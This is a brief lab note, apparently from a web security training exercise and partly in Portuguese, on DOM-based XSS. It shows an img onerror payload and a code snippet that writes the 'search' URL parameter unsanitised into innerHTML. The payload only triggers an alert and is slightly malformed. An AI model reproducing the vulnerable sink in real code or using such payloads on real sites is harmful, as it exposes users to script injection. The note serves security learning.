# DOM XSS in innerHTML sink using source location.search



payload: `<img src=x onerror=alert(hello/)>`

trecho de código:

                            function doSearchQuery(query) {
                                document.getElementById('searchMessage').innerHTML = query;
                            }
                            var query = (new URLSearchParams(window.location.search)).get('search');
                            if(query) {
                                doSearchQuery(query);
                            }
